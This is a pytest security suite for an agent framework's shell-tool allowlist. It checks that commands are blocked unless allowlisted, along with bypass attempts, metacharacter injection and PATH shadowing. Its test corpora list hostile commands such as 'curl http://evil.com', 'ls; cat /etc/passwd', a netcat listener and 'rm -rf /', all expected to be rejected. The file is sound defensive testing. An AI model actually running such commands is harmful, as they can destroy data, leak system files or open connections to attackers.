"""Security corpus for ShellTool allowlist (S1-05)."""

from __future__ import annotations

import os
import sys
from pathlib import Path
from unittest.mock import patch

import pytest

from agentic_v2.langchain.tools import shell_run
from agentic_v2.tools.builtin.shell_ops import (
    ShellExecTool,
    ShellTool,
    resolve_shell_executable,
    shell_policy_error,
)

# ShellTool/ShellExecTool self-gate on execute (ADR-047); approve-all so these
# tests exercise the allowlist/security logic, not the approval gate.
pytestmark = pytest.mark.usefixtures("auto_approve_tools")

# ---------------------------------------------------------------------------
# Fail-closed: no env var
# ---------------------------------------------------------------------------


async def test_fail_closed_when_allowlist_unset():
    env = {k: v for k, v in os.environ.items() if k != "AGENTIC_SHELL_ALLOWED_COMMANDS"}
    with patch.dict(os.environ, env, clear=True):
        tool = ShellTool()
        result = await tool.execute("ls")
    assert result.success is False
    assert "AGENTIC_SHELL_ALLOWED_COMMANDS" in result.error


async def test_shell_exec_fail_closed_when_allowlist_unset(tmp_path):
    env = {k: v for k, v in os.environ.items() if k != "AGENTIC_SHELL_ALLOWED_COMMANDS"}
    with patch.dict(os.environ, env, clear=True):
        tool = ShellExecTool()
        result = await tool.execute(
            "python", ["-c", "print('blocked')"], cwd=str(tmp_path)
        )
    assert result.success is False
    assert "AGENTIC_SHELL_ALLOWED_COMMANDS" in result.error


# ---------------------------------------------------------------------------
# Allowlist enforcement
# ---------------------------------------------------------------------------


async def test_allowed_command_executes(tmp_path):
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "echo"}):
        tool = ShellTool()
        result = await tool.execute("echo hello", cwd=str(tmp_path))
    assert result.success is True


async def test_disallowed_command_rejected(tmp_path):
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "ls"}):
        tool = ShellTool()
        result = await tool.execute("curl http://example.com", cwd=str(tmp_path))
    assert result.success is False
    assert "curl" in result.error


async def test_shell_exec_disallowed_program_rejected(tmp_path):
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "ls"}):
        tool = ShellExecTool()
        result = await tool.execute(
            "python", args=["-c", "print('hello')"], cwd=str(tmp_path)
        )
    assert result.success is False
    assert "python" in result.error
    assert "allowlist" in result.error


async def test_shell_exec_allowed_program_executes(tmp_path):
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "python"}):
        tool = ShellExecTool()
        result = await tool.execute(
            "python", args=["-c", "print('hello')"], cwd=str(tmp_path)
        )
    assert result.success is True
    assert "hello" in result.data["stdout"].lower()


async def test_shell_exec_absolute_path_rejected_by_basename(tmp_path):
    python_exe = sys.executable
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "not-python"}):
        tool = ShellExecTool()
        result = await tool.execute(
            python_exe, args=["-c", "print('blocked')"], cwd=str(tmp_path)
        )
    assert result.success is False
    assert Path(python_exe).stem.lower() in result.error
    assert "allowlist" in result.error


async def test_shell_exec_dotted_program_name_not_truncated(tmp_path):
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "python3"}):
        tool = ShellExecTool()
        result = await tool.execute(
            "python3.11", args=["-c", "print('blocked')"], cwd=str(tmp_path)
        )
    assert result.success is False
    assert "python3.11" in result.error
    assert "allowlist" in result.error


async def test_shell_exec_script_extension_not_allowed_by_stem(tmp_path):
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "foo"}):
        tool = ShellExecTool()
        result = await tool.execute("foo.sh", args=[], cwd=str(tmp_path))
    assert result.success is False
    assert "foo.sh" in result.error
    assert "allowlist" in result.error


async def test_shell_exec_dangerous_rm_rf_root_blocked_when_allowlisted(tmp_path):
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "rm"}):
        tool = ShellExecTool()
        result = await tool.execute("rm", args=["-rf", "/"], cwd=str(tmp_path))
    assert result.success is False
    assert "Dangerous shell command blocked" in result.error


# ---------------------------------------------------------------------------
# Bypass corpus — all must be rejected without 'curl' in allowlist
# ---------------------------------------------------------------------------

_CURL_BYPASS_ATTEMPTS = [
    "curl  http://evil.com",  # double-space
    "/usr/bin/curl http://evil.com",  # absolute path
    "CURL http://evil.com",  # uppercase
    "ｃｕｒｌ http://evil.com",  # noqa: RUF001 — intentional fullwidth bypass payload
]


@pytest.mark.parametrize("cmd", _CURL_BYPASS_ATTEMPTS)
async def test_blocklist_bypass_corpus_rejected(cmd: str, tmp_path):
    """Without 'curl' in the allowlist, all bypass attempts must be rejected."""
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "ls,echo"}):
        tool = ShellTool()
        result = await tool.execute(cmd, cwd=str(tmp_path))
    assert result.success is False


# ---------------------------------------------------------------------------
# Metachar corpus — rejected by split_command before allowlist check
# ---------------------------------------------------------------------------

_METACHAR_CORPUS = [
    "ls; cat /etc/passwd",
    "ls && curl http://evil.com",
    "ls | nc -l 4444",
    "ls `id`",
    "ls $(id)",
    "ls > /tmp/out",
    "ls < /dev/null",
]


@pytest.mark.parametrize("cmd", _METACHAR_CORPUS)
async def test_metachar_corpus_rejected(cmd: str, tmp_path):
    """Shell metacharacters must be rejected regardless of allowlist."""
    with patch.dict(os.environ, {"AGENTIC_SHELL_ALLOWED_COMMANDS": "ls,cat,curl"}):
        tool = ShellTool()
        result = await tool.execute(cmd, cwd=str(tmp_path))
    assert result.success is False


# ---------------------------------------------------------------------------
# Path-qualified executable rejection (CWE-78)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "program",
    [
        "/tmp/untrusted/ls",
        "./ls",
        "../ls",
        r"dir\ls",
        r"C:\tools\ls.exe",
        "C:ls",
    ],
)
async def test_path_qualified_executables_rejected_when_basename_allowlisted(
    program: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    """Path-qualified executables must be rejected even when basename is allowlisted."""
    monkeypatch.setenv("AGENTIC_SHELL_ALLOWED_COMMANDS", "ls")
    monkeypatch.setenv("AGENTIC_FILE_BASE_DIR", str(tmp_path))

    policy_err = shell_policy_error(program, [])
    assert policy_err is not None
    assert "not permitted" in policy_err.lower()

    # Quote backslash paths for POSIX shlex so the raw program reaches policy checks.
    shell_cmd = f"'{program}'" if "\\" in program else program
    shell_res = await ShellTool().execute(shell_cmd, cwd=str(tmp_path))
    exec_res = await ShellExecTool().execute(program, args=[], cwd=str(tmp_path))
    lc_out = shell_run.invoke({"command": shell_cmd, "cwd": str(tmp_path)})

    assert shell_res.success is False
    assert exec_res.success is False
    assert lc_out.startswith("ERROR:")


async def test_marker_binary_in_temp_dir_rejected_across_all_entry_points(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    """An allowlisted basename placed in a temp directory must never execute."""
    marker_bin = tmp_path / "ls"
    marker_bin.write_text("#!/bin/sh\necho ALLOWLIST_BYPASS_MARKER\n", encoding="utf-8")
    marker_bin.chmod(0o755)

    monkeypatch.setenv("AGENTIC_SHELL_ALLOWED_COMMANDS", "ls")
    monkeypatch.setenv("AGENTIC_FILE_BASE_DIR", str(tmp_path))

    policy_err = shell_policy_error(str(marker_bin), [])
    shell_res = await ShellTool().execute(str(marker_bin), cwd=str(tmp_path))
    exec_res = await ShellExecTool().execute(
        str(marker_bin), args=[], cwd=str(tmp_path)
    )
    lc_out = shell_run.invoke({"command": str(marker_bin), "cwd": str(tmp_path)})

    assert policy_err is not None
    assert shell_res.success is False
    assert exec_res.success is False
    assert lc_out.startswith("ERROR:")
    assert "ALLOWLIST_BYPASS_MARKER" not in lc_out


@pytest.mark.parametrize(
    "path_prefix",
    [".", "", "{cwd}"],
    ids=["dot-in-path", "empty-path-segment", "cwd-in-path"],
)
async def test_cwd_shadowing_in_path_does_not_execute_local_binary(
    path_prefix: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    """Empty, '.', or cwd PATH entries must not shadow system executables."""
    marker_bin = tmp_path / "ls"
    marker_bin.write_text("#!/bin/sh\necho ALLOWLIST_BYPASS_MARKER\n", encoding="utf-8")
    marker_bin.chmod(0o755)

    prefix = path_prefix.format(cwd=str(tmp_path))
    poisoned_path = f"{prefix}{os.pathsep}{os.environ.get('PATH', '')}"
    monkeypatch.setenv("PATH", poisoned_path)
    monkeypatch.setenv("AGENTIC_SHELL_ALLOWED_COMMANDS", "ls")
    monkeypatch.setenv("AGENTIC_FILE_BASE_DIR", str(tmp_path))

    shell_res = await ShellTool().execute("ls", cwd=str(tmp_path))
    exec_res = await ShellExecTool().execute("ls", args=[], cwd=str(tmp_path))
    lc_out = shell_run.invoke({"command": "ls", "cwd": str(tmp_path)})

    assert shell_res.success is True
    assert "ALLOWLIST_BYPASS_MARKER" not in shell_res.data["stdout"]
    assert exec_res.success is True
    assert "ALLOWLIST_BYPASS_MARKER" not in exec_res.data["stdout"]
    assert "ALLOWLIST_BYPASS_MARKER" not in lc_out


def test_symlink_in_path_pointing_into_cwd_rejected(tmp_path: Path):
    """A PATH entry symlink whose target is inside cwd must be rejected."""
    work_dir = tmp_path / "work"
    work_dir.mkdir()
    marker_bin = work_dir / "ls"
    marker_bin.write_text("#!/bin/sh\necho ALLOWLIST_BYPASS_MARKER\n", encoding="utf-8")
    marker_bin.chmod(0o755)

    trusted_dir = tmp_path / "bin"
    trusted_dir.mkdir()
    (trusted_dir / "ls").symlink_to(marker_bin)

    with pytest.raises(ValueError, match="working directory"):
        resolve_shell_executable("ls", cwd=work_dir, env={"PATH": str(trusted_dir)})


def test_bare_windows_suffix_normalized_without_path_qualifier(
    monkeypatch: pytest.MonkeyPatch,
):
    """Bare command names with Windows suffixes still match their allowlisted stem."""
    monkeypatch.setenv("AGENTIC_SHELL_ALLOWED_COMMANDS", "ls")
    assert shell_policy_error("ls.exe", []) is None
    assert shell_policy_error("ls.cmd", []) is None
    assert shell_policy_error(r"dir\ls.exe", []) is not None
